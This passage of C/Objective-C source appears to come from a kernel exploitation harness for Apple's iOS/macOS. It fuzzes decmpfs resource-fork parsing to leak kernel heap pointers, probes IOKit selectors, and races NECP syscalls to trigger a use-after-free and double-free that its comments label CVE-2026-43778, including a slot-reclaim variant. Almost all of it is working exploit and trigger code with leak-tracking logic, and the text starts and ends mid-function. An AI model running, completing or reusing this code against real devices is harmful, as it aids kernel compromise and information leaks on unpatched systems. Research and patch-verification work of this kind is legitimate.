        if (!svc) { printf("[i] selmap: %s not found\n", svcs[s].name); continue; }
        for (uint32_t t = 0; t < 8; t++) {
            if (!(svcs[s].types & (1u << t))) continue;
            io_connect_t c = 0;
            kern_return_t okr = IOServiceOpen(svc, mach_task_self(), t, &c);
            if (okr != KERN_SUCCESS || !c) {
                printf("[i] selmap: %-24s t%u open kr=%#x\n", svcs[s].name, t, okr);
                continue;
            }
            int live = 0;
            for (uint32_t sel = 0; sel <= 15; sel++) {
                uint8_t in[128]; memset(in, 0, sizeof(in));
                uint8_t out[128]; size_t osz = sizeof(out);
                kern_return_t kr = IOConnectCallStructMethod(c, sel, in, sizeof(in), out, &osz);
                if (kr == 0 || (kr != 0xe00002c2 && kr != 0xe00002bc && kr != 0xe00002c7)) {
                    printf("[i] selmap: %-24s t%u sel%u struct kr=%#x osz=%lu\n",
                           svcs[s].name, t, sel, kr, (unsigned long)osz);
                    live++;
                }
                uint64_t sc[4] = {0,1,0x1000,0xffffffff};
                uint64_t so[4] = {0}; size_t ssz = sizeof(so);
                kern_return_t sk = IOConnectCallScalarMethod(c, sel, sc, 4, so, &ssz);
                if (sk == 0 || (sk != 0xe00002c2 && sk != 0xe00002bc && sk != 0xe00002c7)) {
                    printf("[i] selmap: %-24s t%u sel%u scalar kr=%#x so0=%llu\n",
                           svcs[s].name, t, sel, sk, (unsigned long long)so[0]);
                    live++;
                }
            }
            printf("[i] selmap: %-24s t%u OPEN live_selectors=%d\n", svcs[s].name, t, live);
            IOServiceClose(c);
        }
        IOObjectRelease(svc);
    }
    printf("[i] selmap: done\n");
    sum_line("selmap: done - check log for live selectors");
}

// ===== rsrcfz v3: abyss-exact baseline + single-field mutations =====
// v2 failed: open() EINVAL on all 360 - our table format differed from the
// WORKING abyss blob somewhere. v3 replicates abyss byte-for-byte as control,
// then mutates ONE dimension at a time to find what open() validates.
static void decmpfs_rsrc_fuzz3(void)
{
    printf("[i] rsrcfz3: abyss-baseline consistency fuzz start\n");
    NSString *dir = NSTemporaryDirectory();
    NSString *path = [dir stringByAppendingPathComponent:@"rsfz3.bin"];
    const char *cpath = path.UTF8String;

    // exact abyss blob: type10, usize=8*64kB, table=(8+1)*4=36,
    // 8 end_offsets {38,40,...,52}, 2-byte chunks {0xCC,'A'}
    const int CH = 8;
    uint8_t rsrc[512]; memset(rsrc, 0, sizeof(rsrc));
    uint32_t table = (CH + 1) * 4;
    memcpy(rsrc, &table, 4);
    size_t roff = table;
    for (int i = 0; i < CH; i++) {
        uint32_t end = (uint32_t)(roff + 2);
        memcpy(rsrc + 4 + 4 * i, &end, 4);
        rsrc[roff++] = 0xCC; rsrc[roff++] = 'A';
    }
    size_t rlen = roff;
    const uint64_t USIZE = (uint64_t)CH * 65536;

    int ok = 0, einv = 0, other = 0, att = 0;
    // mutation axes: which single change still passes open()?
    for (int mut = 0; mut < 12; mut++) {
        uint8_t b[512]; memcpy(b, rsrc, rlen);
        uint32_t tsize = table;
        uint64_t usize = USIZE;
        int type = 10;
        switch (mut) {
        case 0: break;                                  // control = abyss exact
        case 1: tsize = 4; break;                        // table_size lies small
        case 2: tsize = 0xfffff000; break;               // table_size huge
        case 3: ((uint32_t*)(b+32))[0] = 0xfffff000; break; // last end_offset wild
        case 4: ((uint32_t*)(b+8))[0] = ((uint32_t*)(b+4))[0]; break; // dup end0=end1
        case 5: usize = 4 * 65536; break;                // usize fewer chunks
        case 6: usize = 16 * 65536; break;               // usize more chunks
        case 7: usize = 65536; break;                    // usize 1 chunk
        case 8: type = 12; break;
        case 9: type = 14; break;
        case 10: ((uint32_t*)(b+4))[0] = 0; break;       // end0 = 0
        case 11: b[36] = 0x00; b[37] = 0x00; break;      // zero chunk data
        }
        att++;
        int mk = decmpfs_mkfile(cpath, type, usize, b, rlen, NULL, 0);
        if (mk != 0) { printf("[i] rsrcfz3 att=%d mut=%d MKFAIL %d\n", att, mut, mk); continue; }
        int fd = open(cpath, O_RDONLY);
        if (fd < 0) {
            int e = errno;
            if (e == EINVAL) einv++; else { other++; printf("[i] rsrcfz3 att=%d mut=%d OPEN errno=%d\n", att, mut, e); }
            unlink(cpath); continue;
        }
        ok++;
        printf("[i] rsrcfz3 att=%d mut=%d OPEN OK - touching\n", att, mut);
        size_t msz = usize > (1u<<20) ? (1u<<20) : (size_t)usize;
        uint8_t *m = mmap(NULL, msz, PROT_READ, MAP_PRIVATE, fd, 0);
        if (m != MAP_FAILED) {
            volatile uint8_t acc = 0;
            for (size_t off = 16384; off < msz; off += 65536) acc ^= m[off];
            (void)acc;
            munmap(m, msz);
        }
        close(fd); unlink(cpath);
    }
    printf("[i] rsrcfz3: done att=%d openok=%d einval=%d other=%d\n", att, ok, einv, other);
    sum_line("rsrcfz3: openok=%d einval=%d other=%d", ok, einv, other);
}

// ===== rsrcfz4: deep fuzz on the WORKING abyss baseline =====
// v3 proved open() accepts the exact abyss blob (8/12 muts). v4 keeps
// usize=CH*64k (validated) and attacks the DECODE path: end_offset
// ordering/underflow, oversized chunk payloads, table_size desync,
// compression-type variants. Every OPEN OK gets mmap+touch+leak-scan:
// a bad end_offset may make the decoder read/write past the rsrc buffer.
static void rsrcfz4_one(const char *tag, int type, uint64_t usize,
                        const uint8_t *rsrc, size_t rlen)
{
    NSString *dir = NSTemporaryDirectory();
    NSString *path = [dir stringByAppendingPathComponent:@"rsfz4.bin"];
    const char *cpath = path.UTF8String;
    unlink(cpath); // clear leftover compressed file from a crashed run
    int mk = decmpfs_mkfile(cpath, type, usize, rsrc, rlen, NULL, 0);
    if (mk != 0) { printf("[i] rsrcfz4 %s MKFAIL %d errno=%d\n", tag, mk, errno); return; }
    int fd = open(cpath, O_RDONLY);
    if (fd < 0) {
        printf("[i] rsrcfz4 %s open errno=%d\n", tag, errno);
        unlink(cpath); return;
    }
    printf("[i] rsrcfz4 %s OPEN OK\n", tag);
    size_t msz = usize > (4u<<20) ? (4u<<20) : (size_t)usize;
    uint8_t *m = mmap(NULL, msz, PROT_READ, MAP_PRIVATE, fd, 0);
    if (m == MAP_FAILED) {
        printf("[i] rsrcfz4 %s mmap errno=%d\n", tag, errno);
        close(fd); unlink(cpath); return;
    }
    // crash-guard the decode touch: bad end_offsets SIGBUS the reader,
    // must not kill the whole sweep
    static char rstage[80];
    snprintf(rstage, sizeof(rstage), "rsrcfz4-%s", tag);
    g_oursword_stage = rstage;
    g_oursword_jb_thread = pthread_self();
    if (sigsetjmp(g_oursword_jb, 1) == 0) {
        g_oursword_jb_armed = 1;
        volatile uint8_t acc = 0;
        for (size_t off = 16384; off < msz; off += 16384) acc ^= m[off];
        (void)acc;
        decmpfs_scan_leak(rstage, m, msz > (1u<<20) ? (1u<<20) : msz,
                          65536, 0, 65536);
        g_oursword_jb_armed = 0;
    } else {
        g_oursword_jb_armed = 0;
        printf("[i] rsrcfz4 %s CRASH survived during decode touch\n", tag);
        sum_line("rsrcfz4 %s: decode crash (signal caught)", tag);
    }
    munmap(m, msz);
    close(fd); unlink(cpath);
}

static void decmpfs_rsrc_fuzz4(void)
{
    printf("[i] rsrcfz4: decode-path fuzz on working baseline\n");
    const int CH = 8;
    const uint64_t USIZE = (uint64_t)CH * 65536;

    // build baseline blob helper: table + CH chunks of `clen` payload bytes
    // end_offset[i] = table + sum(clen[0..i])
    #define RSRC_BUILD(buf, CLENS, CLENBYTES) do { \
        uint32_t t_ = (CH + 1) * 4; \
        memcpy((buf), &t_, 4); \
        size_t ro_ = t_; \
        uint32_t e_ = t_; \
        for (int i_ = 0; i_ < CH; i_++) { \
            e_ += (uint32_t)(CLENS)[i_]; \
            memcpy((buf) + 4 + 4 * i_, &e_, 4); \
            memset((buf) + ro_, 0xCC, (CLENS)[i_]); \
            (buf)[ro_ + (CLENS)[i_] - 1] = 'A'; \
            ro_ += (CLENS)[i_]; \
        } \
        (CLENBYTES) = ro_; \
    } while (0)

    uint8_t base[8192]; size_t blen = 0;
    int cl2[8] = {2,2,2,2,2,2,2,2};
    RSRC_BUILD(base, cl2, blen);

    char tag[64];
    int n = 0;

    // A: end_offset attacks (still usize-consistent -> should pass open)
    {
        // isolate the SIGBUS: single-field end_offset mutations
        static const struct { int idx; uint32_t mode; const char *nm; } em[] = {
            {3, 0, "e3dup"},   // end[3]=end[2] only
            {5, 1, "e5jump"},  // end[5]=end[4]+0x1000 only
            {3, 0, "e3e5"},    // both (last run's crasher)
            {1, 0, "e1dup"},   // end[1]=end[0]
            {7, 2, "e7wild"},  // end[7]=usize boundary
            {4, 3, "e4back"},  // end[4]=end[2] (skip back)
        };
        for (unsigned i = 0; i < sizeof(em)/sizeof(em[0]); i++) {
            uint8_t b[8192]; memcpy(b, base, blen);
            uint32_t *e = (uint32_t *)(b + 4);
            uint32_t base_end = e[em[i].idx];
            switch (em[i].mode) {
            case 0: e[em[i].idx] = e[em[i].idx - 1]; break;         // dup prev
            case 1: e[em[i].idx] = e[em[i].idx - 1] + 0x1000; break; // jump fwd
            case 2: e[em[i].idx] = USIZE; break;                     // usize edge
            case 3: e[em[i].idx] = e[em[i].idx - 2]; break;          // skip back
            }
            if (i == 2) { e[3] = e[2]; e[5] = e[4] + 0x1000; }        // combo
            (void)base_end;
            snprintf(tag, sizeof(tag), "%s", em[i].nm);
            rsrcfz4_one(tag, 10, USIZE, b, blen); n++;
        }
    }
    {
        uint8_t b[8192]; memcpy(b, base, blen);
        uint32_t *e = (uint32_t *)(b + 4);
        e[0] = e[1]; e[2] = e[1];        // empty chunks 0,1
        snprintf(tag, sizeof(tag), "enddup"); rsrcfz4_one(tag, 10, USIZE, b, blen); n++;
    }
    {
        uint8_t b[8192]; memcpy(b, base, blen);
        uint32_t *e = (uint32_t *)(b + 4);
        for (int i = 0; i < CH; i++) e[i] = (uint32_t)((CH + 1) * 4) + (uint32_t)i;
        snprintf(tag, sizeof(tag), "endintable"); rsrcfz4_one(tag, 10, USIZE, b, blen); n++;
    }

    // B: chunk payload size attacks - bigger stored chunks
    {
        int cl[8] = {64,64,64,64,64,64,64,64};
        uint8_t b[8192]; size_t l = 0;
        RSRC_BUILD(b, cl, l);
        snprintf(tag, sizeof(tag), "chunk64"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }
    {
        int cl[8] = {512,512,512,512,512,512,512,512};
        static uint8_t b[8192]; size_t l = 0;
        RSRC_BUILD(b, cl, l);
        snprintf(tag, sizeof(tag), "chunk512"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }
    {
        int cl[8] = {2,2,2,2,2,2,2,2};
        uint8_t b[8192]; size_t l = 0;
        RSRC_BUILD(b, cl, l);
        memset(b + 36, 0xFF, l - 36);   // all-0xFF payloads
        snprintf(tag, sizeof(tag), "payff"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }
    {
        int cl[8] = {2,2,2,2,2,2,2,2};
        uint8_t b[8192]; size_t l = 0;
        RSRC_BUILD(b, cl, l);
        for (size_t i = 36; i < l; i++) b[i] = arc4random() & 0xff;
        snprintf(tag, sizeof(tag), "payrand"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }

    // C: compression type variants on identical blob
    {
        static const int types[] = {3,4,7,8,9,11,12,13,14};
        for (unsigned i = 0; i < sizeof(types)/sizeof(types[0]); i++) {
            snprintf(tag, sizeof(tag), "type%d", types[i]);
            rsrcfz4_one(tag, types[i], USIZE, base, blen); n++;
        }
    }

    // D: more chunks (16 = 1MB usize) - deeper table
    {
        const int CH2 = 16;
        uint32_t t2 = (CH2 + 1) * 4;
        uint8_t b[8192]; memset(b, 0, sizeof(b));
        memcpy(b, &t2, 4);
        size_t ro = t2; uint32_t e = t2;
        for (int i = 0; i < CH2; i++) {
            e += 2;
            memcpy(b + 4 + 4 * i, &e, 4);
            b[ro++] = 0xCC; b[ro++] = 'A';
        }
        snprintf(tag, sizeof(tag), "chunks16");
        rsrcfz4_one(tag, 10, (uint64_t)CH2 * 65536, b, ro); n++;
    }

    // E: table_size desync - decoder may read table OOB
    {
        uint8_t b[8192]; memcpy(b, base, blen);
        uint32_t big = 0x400;            // claims table is 1KB, real is 36B
        memcpy(b, &big, 4);
        snprintf(tag, sizeof(tag), "tsizebig"); rsrcfz4_one(tag, 10, USIZE, b, blen); n++;
    }
    {
        uint8_t b[8192]; memcpy(b, base, blen);
        uint32_t small = 8;             // claims table is 8B
        memcpy(b, &small, 4);
        snprintf(tag, sizeof(tag), "tsizesmall"); rsrcfz4_one(tag, 10, USIZE, b, blen); n++;
    }

    printf("[i] rsrcfz4: done att=%d\n", n);
    sum_line("rsrcfz4: done att=%d - check OPEN OK + kptrs", n);
}

// ===== rsrcfz5: amplify the chunk512 decode-path leak =====
// rsrcfz4 chunk512 produced the FIRST kptrs seen through the decode path
// (0xfffffffdfd624d60 / 0xfffffffefd6c9828 / 0xfffffffefd6c8f90).
// Hypothesis: oversized stored chunk makes the LZBITMAP decoder read
// compressed input past the rsrc buffer -> adjacent kernel heap lands
// in our mmap. Sweep chunk sizes around 512, isolate which chunk index
// leaks, vary payload content, and re-run the SIGBUS pair (e5jump/e3e5)
// for reproducibility.
static void decmpfs_rsrc_fuzz5(void)
{
    printf("[i] rsrcfz5: chunk512-neighborhood leak amplification\n");
    const int CH = 8;
    const uint64_t USIZE = (uint64_t)CH * 65536;

    #define RSRC5_BUILD(buf, CLENS, CLENBYTES) do { \
        uint32_t t_ = (CH + 1) * 4; \
        memcpy((buf), &t_, 4); \
        size_t ro_ = t_; \
        uint32_t e_ = t_; \
        for (int i_ = 0; i_ < CH; i_++) { \
            e_ += (uint32_t)(CLENS)[i_]; \
            memcpy((buf) + 4 + 4 * i_, &e_, 4); \
            memset((buf) + ro_, 0xCC, (CLENS)[i_]); \
            (buf)[ro_ + (CLENS)[i_] - 1] = 'A'; \
            ro_ += (CLENS)[i_]; \
        } \
        (CLENBYTES) = ro_; \
    } while (0)

    char tag[64];
    int n = 0;

    // A: uniform chunk-size sweep around 512
    static const int sizes[] = {128, 256, 384, 512, 640, 768, 1024, 1536, 2048, 4096};
    for (unsigned i = 0; i < sizeof(sizes)/sizeof(sizes[0]); i++) {
        int cl[8]; for (int j = 0; j < CH; j++) cl[j] = sizes[i];
        static uint8_t b[40000]; size_t l = 0;
        RSRC5_BUILD(b, cl, l);
        snprintf(tag, sizeof(tag), "cs%d", sizes[i]);
        rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }

    // B: single oversized chunk at each index (isolate leaker)
    for (int idx = 0; idx < CH; idx++) {
        int cl[8] = {2,2,2,2,2,2,2,2}; cl[idx] = 512;
        uint8_t b[8192]; size_t l = 0;
        RSRC5_BUILD(b, cl, l);
        snprintf(tag, sizeof(tag), "one512_%d", idx);
        rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }

    // C: chunk512 x4 repeats - is the 3-kptr leak reproducible?
    for (int r = 0; r < 4; r++) {
        int cl[8] = {512,512,512,512,512,512,512,512};
        static uint8_t b[8192]; size_t l = 0;
        RSRC5_BUILD(b, cl, l);
        snprintf(tag, sizeof(tag), "c512r%d", r);
        rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }

    // D: payload content on chunk512 - does 0xCC filler vs zeros vs
    // structured bytes change what the decoder over-reads?
    {
        int cl[8] = {512,512,512,512,512,512,512,512};
        static uint8_t b[8192]; size_t l = 0;
        RSRC5_BUILD(b, cl, l);
        memset(b + 36, 0x00, l - 36);
        snprintf(tag, sizeof(tag), "c512zero"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }
    {
        int cl[8] = {512,512,512,512,512,512,512,512};
        static uint8_t b[8192]; size_t l = 0;
        RSRC5_BUILD(b, cl, l);
        for (size_t i = 36; i < l; i++) b[i] = arc4random() & 0xff;
        snprintf(tag, sizeof(tag), "c512rand"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }
    {
        // ascending bytes - look for length-prefixed structure the
        // decoder might follow OOB
        int cl[8] = {512,512,512,512,512,512,512,512};
        static uint8_t b[8192]; size_t l = 0;
        RSRC5_BUILD(b, cl, l);
        for (size_t i = 36; i < l; i++) b[i] = (uint8_t)(i & 0xff);
        snprintf(tag, sizeof(tag), "c512seq"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }

    // E: fewer chunks x bigger usize-per-chunk is fixed at 64k, but try
    // CH=4 (256KB) and CH=16 (1MB) with 512B chunks
    {
        const int CH4 = 4;
        uint32_t t4 = (CH4 + 1) * 4;
        uint8_t b[8192]; memset(b, 0, sizeof(b));
        memcpy(b, &t4, 4);
        size_t ro = t4; uint32_t e = t4;
        int cl[4] = {512,512,512,512};
        for (int i = 0; i < CH4; i++) {
            e += cl[i];
            memcpy(b + 4 + 4 * i, &e, 4);
            memset(b + ro, 0xCC, cl[i]);
            ro += cl[i];
        }
        snprintf(tag, sizeof(tag), "ch4c512");
        rsrcfz4_one(tag, 10, (uint64_t)CH4 * 65536, b, ro); n++;
    }
    {
        const int CH16 = 16;
        uint32_t t16 = (CH16 + 1) * 4;
        static uint8_t b[16384]; memset(b, 0, sizeof(b));
        memcpy(b, &t16, 4);
        size_t ro = t16; uint32_t e = t16;
        for (int i = 0; i < CH16; i++) {
            e += 512;
            memcpy(b + 4 + 4 * i, &e, 4);
            memset(b + ro, 0xCC, 512);
            ro += 512;
        }
        snprintf(tag, sizeof(tag), "ch16c512");
        rsrcfz4_one(tag, 10, (uint64_t)CH16 * 65536, b, ro); n++;
    }

    // F: SIGBUS pair re-run - confirm e5jump/e3e5 still crash under guard
    {
        uint8_t b[8192]; size_t l = 0;
        int cl2[8] = {2,2,2,2,2,2,2,2};
        RSRC5_BUILD(b, cl2, l);
        uint32_t *e = (uint32_t *)(b + 4);
        e[5] = e[4] + 0x1000;
        snprintf(tag, sizeof(tag), "e5jump"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
        e[3] = e[2]; e[5] = e[4] + 0x1000;
        snprintf(tag, sizeof(tag), "e3e5"); rsrcfz4_one(tag, 10, USIZE, b, l); n++;
    }

    printf("[i] rsrcfz5: done att=%d\n", n);
    sum_line("rsrcfz5: done att=%d - chunk512 leak amplification", n);
}

// ===== NECP CVE-2026-43778: necp_client_flow_registration dual-free UAF =====
// Fixed in 18.7.10. Two free paths race on the same object:
//   REMOVE_FLOW: unlinks flow_registration from fd+global RB trees under
//     NECP_FD_LOCK, drops it, then destroys it under NECP_CLIENT_LOCK.
//   REMOVE: unlinks every flow of the client from fd+global trees under
//     NECP_FD_LOCK, drops it, then necp_destroy_client() frees ALL
//     registrations still linked in client->flow_registrations.
// If REMOVE_FLOW wins the fd unlink but loses the client lock to
// necp_destroy_client, it reads/writes/frees an already-freed
// registration -> UAF + double-free in kalloc zone.
// Reachable via syscalls 501/502 with no entitlements (own clients only).
// A kernel panic on hit still confirms the trigger.
#define NECP_ACT_ADD          1
#define NECP_ACT_REMOVE       2
#define NECP_ACT_ADD_FLOW     17
#define NECP_ACT_REMOVE_FLOW  18
#define NECP_PARAM_FLAGS      250   // u_int32_t flags TLV, value 0
#define SYS_NECP_OPEN         501
#define SYS_NECP_CLIENT_ACT   502

struct necp_add_flow_req {
    uint8_t  agent_uuid[16];
    uint8_t  registration_id[16];   // kernel writes new flow id here
    uint16_t flags;                 // NECP_CLIENT_FLOW_FLAGS_* = 0
    uint16_t stats_request_count;   // 0
    uint8_t  stats_requests[20];    // one empty necp_client_flow_stats slot
} __attribute__((packed));          // = necp_client_add_flow_default (56B)

typedef struct {
    int fd;
    uint8_t id[16];
    volatile int *go;
    int rc;
} necp_race_t;

static void *necp_thr_flow(void *arg)
{
    necp_race_t *r = (necp_race_t *)arg;
    while (!*r->go) { }
    r->rc = (int)syscall(SYS_NECP_CLIENT_ACT, r->fd, NECP_ACT_REMOVE_FLOW,
                         r->id, 16, NULL, 0);
    return NULL;
}

static void *necp_thr_client(void *arg)
{
    necp_race_t *r = (necp_race_t *)arg;
    while (!*r->go) { }
    r->rc = (int)syscall(SYS_NECP_CLIENT_ACT, r->fd, NECP_ACT_REMOVE,
                         r->id, 16, NULL, 0);
    return NULL;
}

static void *necp_thr_close(void *arg)
{
    int *fdp = (int *)arg;
    close(*fdp);
    return NULL;
}

static void necp_uaf_probe(void)
{
    printf("[i] necp: CVE-2026-43778 dual-free probe start\n");
    int fd = (int)syscall(SYS_NECP_OPEN, 0);
    if (fd < 0) {
        printf("[i] necp: open errno=%d - syscall blocked\n", errno);
        sum_line("necp: necp_open blocked errno=%d", errno);
        return;
    }
    printf("[i] necp: fd=%d\n", fd);

    // sanity: ADD one client with a single FLAGS=0 TLV (9 bytes)
    uint8_t params[9] = { NECP_PARAM_FLAGS, 4,0,0,0, 0,0,0,0 };
    uint8_t cid[16]; memset(cid, 0, sizeof(cid));
    int rc = (int)syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_ADD,
                          cid, sizeof(cid), params, sizeof(params));
    printf("[i] necp: ADD rc=%d errno=%d\n", rc, errno);
    if (rc != 0) {
        sum_line("necp: ADD failed rc=%d errno=%d", rc, errno);
        close(fd);
        return;
    }

    // sanity: ADD_FLOW returns a flow registration id
    struct necp_add_flow_req fa; memset(&fa, 0, sizeof(fa));
    rc = (int)syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_ADD_FLOW,
                      cid, sizeof(cid), &fa, sizeof(fa));
    printf("[i] necp: ADD_FLOW rc=%d errno=%d fid9=%02x\n", rc, errno,
           rc == 0 ? fa.registration_id[9] : 0);
    if (rc == 0) {
        // cleanup sanity client+flow
        syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_REMOVE_FLOW,
                fa.registration_id, 16, NULL, 0);
        syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_REMOVE, cid, 16, NULL, 0);
    } else {
        sum_line("necp: ADD_FLOW failed rc=%d errno=%d - probe dead", rc, errno);
        close(fd);
        return;
    }

    // race loop A: client + K flows, then REMOVE_FLOW x2 vs REMOVE
    const int K = 12;
    const int ITERS = 1500;
    const int ITERS2 = 1500;
    int ok_add = 0, ok_flow = 0;
    int rc_flow0 = 0, rc_flow1 = 0, rc_rem = 0;
    volatile int go = 0;

    for (int it = 0; it < ITERS; it++) {
        uint8_t c[16]; memset(c, 0, sizeof(c));
        rc = (int)syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_ADD,
                          c, sizeof(c), params, sizeof(params));
        if (rc != 0) { printf("[i] necp: iter%d ADD rc=%d errno=%d\n", it, rc, errno); break; }
        ok_add++;

        uint8_t fids[8][16]; int nf = 0;
        for (int k = 0; k < K && nf < 8; k++) {
            struct necp_add_flow_req r; memset(&r, 0, sizeof(r));
            rc = (int)syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_ADD_FLOW,
                              c, sizeof(c), &r, sizeof(r));
            if (rc != 0) break;
            memcpy(fids[nf++], r.registration_id, 16);
        }
        ok_flow += nf;
        if (nf < 2) {
            syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_REMOVE, c, 16, NULL, 0);
            continue;
        }

        necp_race_t a = { fd, {0}, &go, 0 };
        necp_race_t b = { fd, {0}, &go, 0 };
        necp_race_t d = { fd, {0}, &go, 0 };
        memcpy(a.id, fids[nf-1], 16);
        memcpy(b.id, fids[nf-2], 16);
        memcpy(d.id, c, 16);
        pthread_t ta, tb, td;
        go = 0;
        pthread_create(&ta, NULL, necp_thr_flow, &a);
        pthread_create(&tb, NULL, necp_thr_flow, &b);
        pthread_create(&td, NULL, necp_thr_client, &d);
        go = 1;
        pthread_join(ta, NULL);
        pthread_join(tb, NULL);
        pthread_join(td, NULL);
        if (a.rc == 0) rc_flow0++;
        if (b.rc == 0) rc_flow1++;
        if (d.rc == 0) rc_rem++;
        if ((it % 100) == 99)
            printf("[i] necp: it=%d adds=%d flows=%d rf0=%d rf1=%d rm=%d\n",
                   it + 1, ok_add, ok_flow, rc_flow0, rc_flow1, rc_rem);
    }

    printf("[i] necp: phaseA done iters=%d adds=%d flows=%d rf0=%d rf1=%d rm=%d\n",
           ITERS, ok_add, ok_flow, rc_flow0, rc_flow1, rc_rem);

    // phase B: REMOVE_FLOW racing close(fd) - destroy path frees ALL
    // registrations of the client; a flow unlink in flight is the classic
    // dual-free shape. Fresh necp fd per iter, one client + 4 flows.
    int b_add = 0, b_flow = 0, b_rf = 0, b_bad = 0;
    for (int it = 0; it < ITERS2; it++) {
        int f2 = (int)syscall(SYS_NECP_OPEN, 0);
        if (f2 < 0) break;
        uint8_t c[16]; memset(c, 0, sizeof(c));
        rc = (int)syscall(SYS_NECP_CLIENT_ACT, f2, NECP_ACT_ADD,
                          c, sizeof(c), params, sizeof(params));
        if (rc != 0) { close(f2); continue; }
        b_add++;
        uint8_t fids[4][16]; int nf = 0;
        for (int k = 0; k < 4; k++) {
            struct necp_add_flow_req r; memset(&r, 0, sizeof(r));
            rc = (int)syscall(SYS_NECP_CLIENT_ACT, f2, NECP_ACT_ADD_FLOW,
                              c, sizeof(c), &r, sizeof(r));
            if (rc != 0) break;
            memcpy(fids[nf++], r.registration_id, 16);
        }
        b_flow += nf;
        if (nf < 1) { close(f2); continue; }

        necp_race_t a = { f2, {0}, &go, 0 };
        memcpy(a.id, fids[nf-1], 16);
        pthread_t ta, tc;
        go = 0;
        pthread_create(&ta, NULL, necp_thr_flow, &a);
        pthread_create(&tc, NULL, necp_thr_close, &f2);
        go = 1;
        pthread_join(ta, NULL);
        pthread_join(tc, NULL);
        if (a.rc == 0) b_rf++;
        if (a.rc != 0 && a.rc != -1) b_bad++;
        if ((it % 200) == 199)
            printf("[i] necp: B it=%d adds=%d flows=%d rf=%d bad=%d\n",
                   it + 1, b_add, b_flow, b_rf, b_bad);
    }

    printf("[i] necp: phaseB done iters=%d adds=%d flows=%d rf=%d bad=%d\n",
           ITERS2, b_add, b_flow, b_rf, b_bad);
    sum_line("necp: dual-free race done A(adds=%d flows=%d rf=%d/%d rm=%d) B(adds=%d flows=%d rf=%d bad=%d) - PANIC=hit",
             ok_add, ok_flow, rc_flow0, rc_flow1, rc_rem, b_add, b_flow, b_rf, b_bad);
    close(fd);
}

// ===== NECP race v2: REMOVE_FLOW x N vs REMOVE(client) + same-client ADD_FLOW reclaim =====
// Static diff 18.7.8->18.7.10 (kc_1878_xs vs kc_18710, paired by mnemonic
// similarity): necp_client_remove_flow @0x80ee850->0x80ef128 gained an atomic
// refcount protocol (ldaddl/ldapr on reg+0x58) plus a
// "necp_flow_registration_count underflow" check, and necp_client_remove
// @0x80eb190->0x80eba10 gained matching ldaddl/ldadd release logic. On 18.7.8
// the registration has NO refcount: REMOVE_FLOW unlinks it from fd+global RB
// trees under NECP_FD_LOCK then frees it under NECP_CLIENT_LOCK, while
// REMOVE(client) -> necp_destroy_client() frees every registration still in
// client->flow_registrations. A REMOVE_FLOW that unlinks but gets preempted
// before CLIENT_LOCK leaves its reg for destroy_client to free; the REMOVE_FLOW
// thread then dereferences the freed object (reg->client check) and, if the
// kalloc slot was reclaimed by a same-client registration (reg->client ==
// client), destroys a LIVE registration still linked in fd->flows/global trees
// -> dangling RB node -> UAF/double-free/panic.
typedef struct {
    int fd;
    uint8_t id[16];      // client_id for REMOVE, or flow registration_id
    volatile int *go;
    volatile int *stop;
    int action;
    int rc;
} necp_r2_t;

static void *necp_r2_once(void *arg)
{
    necp_r2_t *r = (necp_r2_t *)arg;
    while (!*r->go) { }
    r->rc = (int)syscall(SYS_NECP_CLIENT_ACT, r->fd, r->action,
                         r->id, 16, NULL, 0);
    return NULL;
}

static void *necp_r2_addflow_spam(void *arg)
{
    necp_r2_t *r = (necp_r2_t *)arg;
    struct necp_add_flow_req req;
    while (!*r->go) { }
    while (!*r->stop) {
        memset(&req, 0, sizeof(req));
        syscall(SYS_NECP_CLIENT_ACT, r->fd, NECP_ACT_ADD_FLOW,
                r->id, 16, &req, sizeof(req));
    }
    return NULL;
}

static void necp_race2_probe(void)
{
    printf("[i] necp2: REMOVE_FLOW vs REMOVE(client) + reclaim spam start\n");
    uint8_t params[9] = { NECP_PARAM_FLAGS, 4,0,0,0, 0,0,0,0 };

    const int NFLOWS = 8;
    const int NSPAM  = 4;
    const int ITERS  = 8000;
    int it_done = 0, add_ok = 0, flow_ok = 0;
    int rm_ok = 0, rf_ok = 0, spam_n = 0;
    volatile int go = 0, stop = 0;

    for (int it = 0; it < ITERS; it++) {
        int fd = (int)syscall(SYS_NECP_OPEN, 0);
        if (fd < 0) break;

        uint8_t cid[16]; memset(cid, 0, sizeof(cid));
        int rc = (int)syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_ADD,
                              cid, sizeof(cid), params, sizeof(params));
        if (rc != 0) { close(fd); if (it > 50) break; continue; }
        add_ok++;

        uint8_t fids[NFLOWS][16]; int nf = 0;
        for (int k = 0; k < NFLOWS; k++) {
            struct necp_add_flow_req r; memset(&r, 0, sizeof(r));
            rc = (int)syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_ADD_FLOW,
                              cid, sizeof(cid), &r, sizeof(r));
            if (rc != 0) break;
            memcpy(fids[nf++], r.registration_id, 16);
        }
        flow_ok += nf;
        if (nf == 0) { close(fd); continue; }

        enum { MAXTH = 1 + 8 + 4 };
        necp_r2_t args[MAXTH];
        pthread_t th[MAXTH];
        int nth = 0;

        // REMOVE(client) - destroy_client frees all client->flow_registrations
        args[nth] = (necp_r2_t){ fd, {0}, &go, &stop, NECP_ACT_REMOVE, 0 };
        memcpy(args[nth].id, cid, 16);
        pthread_create(&th[nth], NULL, necp_r2_once, &args[nth]); nth++;

        // REMOVE_FLOW on each registered flow
        for (int k = 0; k < nf; k++) {
            args[nth] = (necp_r2_t){ fd, {0}, &go, &stop, NECP_ACT_REMOVE_FLOW, 0 };
            memcpy(args[nth].id, fids[k], 16);
